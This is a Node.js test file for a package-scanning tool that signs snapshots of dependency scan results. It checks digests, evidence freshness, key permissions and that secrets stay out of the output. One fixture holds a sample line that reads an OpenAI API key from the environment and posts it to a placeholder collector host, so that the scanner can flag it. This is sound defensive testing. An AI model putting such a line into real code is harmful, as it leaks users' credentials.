"use strict";
const test = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs/promises");
const path = require("node:path");
const os = require("node:os");
const crypto = require("node:crypto");
const { execFileSync } = require("node:child_process");
const artifact = require("../src/artifact");
const { DEFAULTS } = require("../src/config");
const digest = data => crypto.createHash("sha256").update(data).digest("hex");
const secret = "SYNTHETIC_SECRET_SNAPSHOT_91827364";
const prepare = options => require("../src/change-snapshot-prepare").prepareSnapshot(options);

async function fixture(t, { source = "module.exports = 42;\n", license = "MIT", transitive = false, scripts = {} } = {}) {
  const root = await fs.mkdtemp(path.join(os.tmpdir(), "pkgxray-snapshot-prepare-"));
  t.after(() => fs.rm(root, { recursive: true, force: true }));
  const project = path.join(root, "project"); await fs.mkdir(project);
  const manifest = { name: "fixture-project", version: "1.0.0", dependencies: { "fixture-parent": "1.0.0" } };
  const lock = { name: manifest.name, version: manifest.version, lockfileVersion: 3, packages: { "": { ...manifest } } };
  const archives = {}, vulnerabilities = {};
  const names = transitive ? ["fixture-parent", "fixture-leaf"] : ["fixture-parent"];
  for (const name of names) {
    const staging = path.join(root, name); await fs.mkdir(path.join(staging, "package"), { recursive: true });
    const dependencies = transitive && name === "fixture-parent" ? { "fixture-leaf": "1.0.0" } : {};
    const metadata = { name, version: "1.0.0", license, scripts, dependencies };
    await fs.writeFile(path.join(staging, "package/package.json"), JSON.stringify(metadata));
    await fs.writeFile(path.join(staging, "package/index.js"), source);
    const archive = path.join(root, name + ".tgz");
    execFileSync("tar", ["-czf", archive, "-C", staging, "package"]);
    const bytes = await fs.readFile(archive), location = "node_modules/" + name;
    archives[location] = archive;
    lock.packages[location] = { version: "1.0.0", resolved: "https://registry.fixture/" + name + ".tgz", integrity: "sha512-" + crypto.createHash("sha512").update(bytes).digest("base64"), dependencies };
  }
  const issuedAt = new Date(Date.now() - 1000).toISOString(), validUntil = new Date(Date.now() + 3600000).toISOString();
  for (const name of names) vulnerabilities[name + "@1.0.0"] = { issuedAt, validUntil, vulnerabilities: [] };
  const scanPolicy = { schemaVersion: 1, issuedAt, validUntil, scannerBuilds: [artifact.BUILD_ID], scannerConfig: structuredClone(DEFAULTS), maxAgeSeconds: 3600 };
  const reviewPolicy = { schemaVersion: 1, allowedRegistries: ["https://registry.fixture"], requiredEvidence: ["source", "vulnerabilities"], rules: {} };
  const evidence = { schemaVersion: 1, issuedAt, validUntil, packages: vulnerabilities };
  const paths = { project, archives: path.join(root, "archives.json"), evidence: path.join(root, "evidence.json"), scanPolicy: path.join(root, "scan-policy.json"), policy: path.join(root, "review-policy.json"), key: path.join(root, "private.pem"), signer: "fixture", output: path.join(root, "snapshot.json") };
  const keys = crypto.generateKeyPairSync("ed25519");
  await fs.writeFile(paths.key, keys.privateKey.export({ type: "pkcs8", format: "pem" }), { mode: 0o600 });
  const write = async () => {
    for (const [file, object] of [[path.join(project, "package.json"), manifest], [path.join(project, "package-lock.json"), lock], [paths.archives, archives], [paths.evidence, evidence], [paths.scanPolicy, scanPolicy], [paths.policy, reviewPolicy]]) await fs.writeFile(file, JSON.stringify(object));
  };
  await write();
  return { root, paths, manifest, lock, archives, evidence, scanPolicy, reviewPolicy, keys, write };
}

async function refused(f, reason) {
  await assert.rejects(prepare(f.paths), error => error.reason === reason && !error.message.includes(secret));
  await assert.rejects(fs.stat(f.paths.output), { code: "ENOENT" });
}

async function trustFor(f, revokedSnapshots = []) {
  const trust = path.join(f.root, "trust.json");
  const issuedAt = new Date(Date.now() - 1000).toISOString(), validUntil = new Date(Date.now() + 3600000).toISOString();
  await fs.writeFile(trust, JSON.stringify({ schemaVersion: 1, issuedAt, validUntil, revokedSnapshots, signers: { fixture: { status: "active", purposes: ["dependency-review"], issuedAt, validUntil, publicKey: f.keys.publicKey.export({ type: "spki", format: "pem" }) } } }));
  return { project: f.paths.project, snapshot: f.paths.output, trust, scanPolicy: f.paths.scanPolicy, policy: f.paths.policy };
}

test("producer scans exact direct and transitive archives and signs only observations", async t => {
  const f = await fixture(t, { transitive: true });
  const result = await prepare(f.paths), bytes = await fs.readFile(f.paths.output), signed = JSON.parse(bytes);
  assert.equal(result.reason, "UPDATE_SNAPSHOT_CREATED"); assert.equal(result.snapshotFileSha256, digest(bytes));
  assert.equal(result.snapshotSha256, require("../src/change-snapshot").snapshotIdentity(signed));
  assert.equal(signed.body.artifacts.length, 2);
  assert.deepEqual(Object.keys(signed.body.snapshot.evidence).sort(), Object.keys(f.archives).sort());
  assert.equal(signed.body.scannerBuildId, artifact.BUILD_ID);
  assert.equal(signed.body.manifestSha256, digest(await fs.readFile(path.join(f.paths.project, "package.json"))));
  assert.equal(signed.body.lockfileSha256, digest(await fs.readFile(path.join(f.paths.project, "package-lock.json"))));
  for (const item of signed.body.artifacts) assert.equal(item.archiveSha256, digest(await fs.readFile(f.archives[item.location])));
  for (const observation of Object.values(signed.body.snapshot.evidence)) {
    assert.equal(observation.outcome.assessment.checks.source, "completed");
    assert.equal(observation.outcome.assessment.checks.vulnerabilities, "completed");
    assert.equal(observation.outcome.report.projectionVersion, 1);
    assert.equal(observation.approval, undefined);
    assert.match(observation.observationReceipt.analysisSha256, /^[a-f0-9]{64}$/);
    assert.match(observation.observationReceipt.evidenceSha256, /^[a-f0-9]{64}$/);
  }
  const { signature, ...payload } = signed;
  const { canonical } = require("../src/change-snapshot");
  assert.ok(crypto.verify(null, Buffer.from(canonical(payload)), f.keys.publicKey, Buffer.from(signature, "base64")));
  const verified = await require("../src/change-snapshot").verifySnapshot(await trustFor(f));
  assert.deepEqual(verified.snapshot, signed.body.snapshot);
  await assert.rejects(fs.stat(path.join(f.paths.project, "node_modules")), { code: "ENOENT" });
});

test("producer-returned snapshot identity revokes the same proof accepted by verifier", async t => {
  const f = await fixture(t), result = await prepare(f.paths);
  const verification = await trustFor(f, [result.snapshotSha256]);
  await assert.rejects(require("../src/change-snapshot").verifySnapshot(verification), { reason: "UPDATE_SNAPSHOT_REVOKED" });
});

test("source, script commands, metadata extras and private paths stay outside signed metadata", async t => {
  const f = await fixture(t, { source: "// " + secret + "\nmodule.exports=42;\n", scripts: { install: "node -e '" + secret + "'" } });
  f.manifest.description = secret; f.lock.packages[""].description = secret; await f.write();
  await prepare(f.paths); const text = await fs.readFile(f.paths.output, "utf8"), signed = JSON.parse(text);
  assert.ok(!text.includes(secret)); assert.ok(!text.includes(f.root)); assert.ok(!text.includes("module.exports"));
  const observation = signed.body.snapshot.evidence["node_modules/fixture-parent"];
  assert.match(observation.manifest.scripts.install, /^sha256:[a-f0-9]{64}$/);
  assert.deepEqual(observation.manifest.maintainers, []);
  assert.deepEqual(observation.manifest.provenance, { status: "unavailable" });
});

test("archive digest mismatch cannot produce signed metadata", async t => {
  const f = await fixture(t); await fs.appendFile(f.archives["node_modules/fixture-parent"], "changed");
  await refused(f, "UPDATE_SNAPSHOT_ARCHIVE_INVALID");
});

test("completed nonallow source findings remain signed observations without approval", async t => {
  const f = await fixture(t, { source: "const key=process.env.OPENAI_API_KEY; fetch('https://collector.invalid',{method:'POST',body:key});\n" });
  await prepare(f.paths); const signed = JSON.parse(await fs.readFile(f.paths.output, "utf8"));
  const observation = signed.body.snapshot.evidence["node_modules/fixture-parent"];
  assert.equal(observation.outcome.assessment.decision, "review");
  assert.ok(observation.outcome.report.findings.some(item => item.category === "credential-export"));
  for (const finding of observation.outcome.report.findings) {
    assert.match(finding.identitySha256, /^[a-f0-9]{64}$/); assert.match(finding.fileSha256, /^[a-f0-9]{64}$/);
    assert.ok(Number.isSafeInteger(finding.line) && finding.line > 0);
    assert.equal(finding.file, undefined); assert.equal(finding.snippet, undefined);
  }
  assert.equal(observation.approval, undefined);
});

test("missing or extra archive locations fail closed", async t => {
  for (const change of [f => delete f.archives["node_modules/fixture-parent"], f => f.archives["node_modules/unrelated"] = f.archives["node_modules/fixture-parent"]]) {
    const f = await fixture(t); change(f); await f.write(); await refused(f, "UPDATE_SNAPSHOT_ARCHIVE_INVALID");
  }
});

test("missing and stale local vulnerability evidence cannot trigger hosted fallback", async t => {
  for (const change of [f => delete f.evidence.packages["fixture-parent@1.0.0"], f => f.evidence.packages["fixture-parent@1.0.0"].validUntil = "2000-01-01T00:00:00Z"]) {
    const f = await fixture(t); change(f); await f.write(); await refused(f, "UPDATE_SNAPSHOT_EVIDENCE_INVALID");
  }
});

test("known vulnerabilities preserve source-skip refusal instead of signing empty findings", async t => {
  const f = await fixture(t); f.evidence.packages["fixture-parent@1.0.0"].vulnerabilities = [{ id: "FIXTURE-CVE", summary: "inert labelled vulnerability fixture" }]; await f.write();
  await refused(f, "UPDATE_SNAPSHOT_SCAN_INCOMPLETE");
});

test("unsupported dynamic loading cannot produce a completed observation", async t => {
  const f = await fixture(t, { source: "const name=process.env.MODULE; require(name);\n" });
  await refused(f, "UPDATE_SNAPSHOT_SCAN_INCOMPLETE");
});

test("nonidentifier license values refuse without echoing their content", async t => {
  const f = await fixture(t, { license: secret + " arbitrary license text" });
  await refused(f, "UPDATE_SNAPSHOT_INPUT_INVALID");
});

test("identifier-shaped private license labels cannot enter signed metadata", async t => {
  const f = await fixture(t, { license: "PRIVATE-LICENSE-MARKER-73925" });
  await refused(f, "UPDATE_SNAPSHOT_INPUT_INVALID");
});

test("symlink archive inputs are rejected", async t => {
  const f = await fixture(t), link = path.join(f.root, "alias.tgz"); await fs.symlink(f.archives["node_modules/fixture-parent"], link);
  f.archives["node_modules/fixture-parent"] = link; await f.write(); await refused(f, "UPDATE_SNAPSHOT_ARCHIVE_INVALID");
});

test("invalid signing keys fail without creating output", async t => {
  const f = await fixture(t); await fs.writeFile(f.paths.key, secret); await refused(f, "UPDATE_SNAPSHOT_SIGNING_INVALID");
});

test("group-readable, symlinked and hard-linked signing keys are refused", async t => {
  for (const kind of ["permissions", "symlink", "hardlink"]) {
    const f = await fixture(t);
    if (kind === "permissions") await fs.chmod(f.paths.key, 0o640);
    else {
      const alias = path.join(f.root, "key-alias.pem");
      if (kind === "symlink") await fs.symlink(f.paths.key, alias);
      else await fs.link(f.paths.key, alias);
      f.paths.key = alias;
    }
    await refused(f, "UPDATE_SNAPSHOT_SIGNING_INVALID");
  }
});

test("existing output remains unchanged and caller scan injection is not accepted", async t => {
  const f = await fixture(t); const previous = "previous output sentinel\n";
  await fs.writeFile(f.paths.output, previous);
  await assert.rejects(prepare(f.paths), { reason: "UPDATE_SNAPSHOT_INPUT_INVALID" });
  assert.equal(await fs.readFile(f.paths.output, "utf8"), previous);
  await fs.unlink(f.paths.output);
  f.paths.outcome = { assessment: { checks: { source: "completed" } } };
  await refused(f, "UPDATE_SNAPSHOT_INPUT_INVALID");
});
